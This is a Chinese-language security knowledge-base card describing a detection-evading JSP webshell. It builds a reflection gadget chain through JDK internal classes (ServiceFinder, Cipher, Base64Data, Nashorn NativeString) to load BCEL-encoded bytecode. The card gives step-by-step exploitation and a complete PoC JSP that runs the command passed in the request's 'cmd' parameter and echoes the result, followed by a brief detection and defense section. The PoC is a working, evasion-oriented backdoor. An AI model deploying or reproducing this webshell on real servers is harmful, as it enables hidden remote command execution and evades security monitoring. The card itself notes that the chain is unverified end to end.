---
id: web-java-classloader-servicefinder-base64data-bcel-wrapper-webshell
title: 包装 BCEL 类加载器的 JSP webshell：ServiceFinder$ServiceName → Cipher → XmlDataSource → Base64Data → NativeString 链触发哈希，加载 $$BCEL$$ 字节码执行
type: scenario
domain: web
path: web/java/classloader
technique: servicefinder-base64data-bcel-wrapper-webshell
tags:
- java
- jsp
- webshell
- classloader
- bcel
- servicefinder
- base64data
- native-string
- gadget-chain
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:24:30+08:00'
  notes: 已对照原文核对（7393 第15节）：原文构造 ServiceFinder$ServiceName(String, URL) 持有 $$BCEL$$ 串 → Array 放入 ServiceFinder$LazyIterator.names → Cipher(CipherSpi, Service, Iterator, String, List) 传 lazyIterator、opmode=1、initialized=true → CipherInputStream(空流) → XMLMessage$XmlDataSource → DataHandler → Base64Data.dataHandler → NativeString(CharSequence, Global) → HashMap.put 触发哈希链加载 BCEL 字节码；卡片步骤与原文代码逐项一致。confidence medium 成立：原文未给出该姿势的端到端执行截图或回显（仅给代码并称其源自某序列化组件早期 BCEL gadget），且依赖 com.sun.xml.internal.* 与 jdk.nashorn.internal.* 内部字段布局和 JDK 版本，卡内已注明思路型构造、需本地验证。路径 web/java/classloader 合法、无来源字段。dedup 候选（Nashorn BCEL 免杀、BCEL 原语、冰蝎载荷组装）均非该 ServiceFinder gadget 包装链。
url: /docs/web/java/classloader/web-java-classloader-servicefinder-base64data-bcel-wrapper-webshell/
draft: false
kb_aliases:
- ServiceFinder BCEL 包装
- Base64Data NativeString gadget
- BCEL ClassLoader 包装绕过
- NativeString hashCode BCEL
- 禁 loadClass 环境下的 BCEL webshell
---

## 一句话结论

在「直接调用 BCEL `ClassLoader.loadClass("$$BCEL$$...")` 会被检测/禁用」的环境里，JSP webshell 可以用反射搭一条 `ServiceFinder$ServiceName → Cipher(CipherInputStream) → XMLMessage$XmlDataSource → DataHandler → Base64Data → NativeString → HashMap.put` 的 gadget 链，借 `NativeString.hashCode` 的调用路径把 `$$BCEL$$...` 送到 BCEL 类加载器，最终由 BCEL 加载的类静态块执行命令（原文称其源自某序列化组件里最早出现的 BCEL gadget，作者未做端到端验证，属思路型构造）。

## 原理

- **入口是哈希计算**：`HashMap.put(nativeString, "111")` 会调用 `NativeString.hashCode()`；Nashorn 的 `NativeString` 用 `CharSequence` 初始化，内部把 `Base64Data` 当字符串内容处理，触发其 `toString`/数据读取路径。
- **Base64Data 与 DataHandler**：`com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data` 的私有字段 `dataHandler` 被反射替换成恶意 `DataHandler`；`Base64Data.toString` 会读 `DataHandler` 的输入流。
- **XmlDataSource + CipherInputStream**：`DataHandler` 包装 `XMLMessage$XmlDataSource("", cipherInputStream)`；`CipherInputStream` 的底层 `Cipher` 被反射构造成 `opmode=1`、`initialized=true` 的「解密」状态，使其输出可控字节。
- **ServiceFinder 注入**：`ServiceFinder$ServiceName(String, URL)` 的 name 传入 `"$$BCEL$$..."` 编码串；把它塞进 `ServiceFinder$LazyIterator` 的 `names` 字段，再作为 `Cipher` 构造器的 `Iterator` 参数；`Cipher` 在 `init` 时遍历 Service 列表，从而把 BCEL 串带进后续的数据路径并交由 BCEL 类加载器解析。
- **为什么绕**：直接 `loadClass` 的调用点不出现；`$$BCEL$$` 字符串藏在反射构造的对象图里，BCEL 加载发生在 JDK 内部类的调用链上，静态检测难以匹配到已知的 webshell 特征；代价是链极长、依赖 JDK 内部类和字段名，稳健性差（版本/补丁变化即失败）。
- **落地执行**：BCEL 解码后的类在静态块里读取临时文件 `CMD` 并执行命令；`HashMap.put` 抛出的异常被 catch，用 `e.getCause().getMessage()` 回显。

## 触发条件

- JDK 8 环境，且 `com.sun.xml.internal.*`、`jdk.nashorn.internal.objects.*` 内部类可反射访问（`setAccessible` 未被禁）。
- 目标 classpath 未被裁剪（JAX-WS/JAXB、Nashorn 模块存在）。
- 攻击者已能执行 JSP 代码，并可把 Base64 的 BCEL 串与命令带入请求/临时文件。
- 原文未给出端到端执行截图，链的可用性依赖具体 JDK 版本与内部字段布局，实战需本地验证。

## 利用步骤

1. 编写并编译恶意类 `Y`（静态块读取 `tmp/CMD` 并执行，输出抛异常携带），用 `com.sun.org.apache.bcel.internal.classfile.Utility.encode(bytes, true)` 生成 `$$BCEL$$...` 串（原文附生成器）。
2. 反射构造 `ServiceFinder$ServiceName`，`name` 为 BCEL 串；放进 `ServiceFinder$LazyIterator` 的 `names` 字段（`Array.newInstance` + `Array.set`）。
3. 反射构造 `Cipher(CipherSpi, Service, Iterator, String, List)`（传入该 LazyIterator），把 `opmode` 置 1、`initialized` 置 true；用空字节流包成 `CipherInputStream`。
4. 反射构造 `XMLMessage$XmlDataSource("", cipherInputStream)` → `DataHandler` → 替换 `Base64Data.dataHandler` → 用 `NativeString(CharSequence, Global)` 包住 Base64Data。
5. `new HashMap<>().put(nativeString, "111")` 触链；catch 异常并回显 `getCause().getMessage()`，BCEL 类的静态块执行命令。

## PoC

```jsp
<%
  String tmp = System.getProperty("java.io.tmpdir");
  java.nio.file.Files.write(java.nio.file.Paths.get(tmp + java.io.File.separator + "CMD"), request.getParameter("cmd").getBytes());
  Class<?> sn = Class.forName("com.sun.xml.internal.ws.util.ServiceFinder$ServiceName");
  java.lang.reflect.Constructor<?> snC = sn.getConstructor(String.class, java.net.URL.class); snC.setAccessible(true);
  Object serviceName = snC.newInstance("$$BCEL$$<Utility.encode(Y.class,true)>", null);
  Object arr = java.lang.reflect.Array.newInstance(sn, 1); java.lang.reflect.Array.set(arr, 0, serviceName);
  Class<?> li = Class.forName("com.sun.xml.internal.ws.util.ServiceFinder$LazyIterator");
  java.lang.reflect.Constructor<?> liC = li.getDeclaredConstructors()[1]; liC.setAccessible(true);
  Object lazy = liC.newInstance(String.class, new ClassLoader());
  java.lang.reflect.Field names = li.getDeclaredField("names"); names.setAccessible(true); names.set(lazy, arr);
  java.lang.reflect.Constructor<?> cipherC = javax.crypto.Cipher.class.getDeclaredConstructor(
      javax.crypto.CipherSpi.class, java.security.Provider.Service.class, java.util.Iterator.class, String.class, java.util.List.class);
  cipherC.setAccessible(true);
  javax.crypto.Cipher cipher = (javax.crypto.Cipher) cipherC.newInstance(null, null, lazy, null, null);
  java.lang.reflect.Field op = javax.crypto.Cipher.class.getDeclaredField("opmode"); op.setAccessible(true); op.set(cipher, 1);
  java.lang.reflect.Field ini = javax.crypto.Cipher.class.getDeclaredField("initialized"); ini.setAccessible(true); ini.set(cipher, true);
  javax.crypto.CipherInputStream cis = new javax.crypto.CipherInputStream(new java.io.ByteArrayInputStream(new byte[0]), cipher);
  Class<?> ds = Class.forName("com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource");
  java.lang.reflect.Constructor<?> dsC = ds.getDeclaredConstructors()[0]; dsC.setAccessible(true);
  javax.activation.DataSource dataSource = (javax.activation.DataSource) dsC.newInstance("", cis);
  javax.activation.DataHandler dh = new javax.activation.DataHandler(dataSource);
  com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data b64 = new com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data();
  java.lang.reflect.Field dhF = b64.getClass().getDeclaredField("dataHandler"); dhF.setAccessible(true); dhF.set(b64, dh);
  Class<?> ns = Class.forName("jdk.nashorn.internal.objects.NativeString");
  java.lang.reflect.Constructor<?> nsC = ns.getDeclaredConstructor(CharSequence.class, jdk.nashorn.internal.objects.Global.class);
  nsC.setAccessible(true);
  Object nativeString = nsC.newInstance(b64, new jdk.nashorn.internal.objects.Global(
      new jdk.nashorn.internal.runtime.Context(new jdk.nashorn.internal.runtime.options.Options(""), null, null)));
  try { new java.util.HashMap<>().put(nativeString, "111"); }
  catch (Throwable e) { response.getOutputStream().write(e.getCause().getMessage().getBytes()); }
%>
```

## 变体与关联

- 变体：BCEL 串可直接换成任意可在链上被加载的字节码（包括 TemplatesImpl 式载荷）；`ServiceName` 的 name 也可换用其它可迭代的 Service 配置。
- 关联：[[web-java-classloader-nashorn-scriptloader-installclass-webshell]]（同为 Nashorn/内部类参与的特殊加载路径）；[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]、[[web-java-rce-methodaccessor-invoke-processimpl-reflection-bypass]]（同文其他无文件执行姿势）。
- 边界：JDK 版本/内部类字段变化、模块强封装、禁反射或裁剪 JAX-WS/Nashorn 时链失效；原文未端到端验证，属思路型构造，confidence 标 medium。

## 检测与防御

- 检测：JSP/流量中出现 `ServiceFinder$ServiceName`、`Base64Data`、`NativeString`、`$$BCEL$$` 与 `CipherInputStream` 组合；反射访问 `com.sun.xml.internal.*`/`jdk.nashorn.internal.*`；BCEL 类加载器调用与非业务类加载。
- 防御：升级 JDK 并启用模块强封装；裁剪/限制 JAX-WS 与 Nashorn 内部 API 的反射访问；禁上传目录执行 JSP；对 webshell 做源码+字节码+运行时行为多维检测。
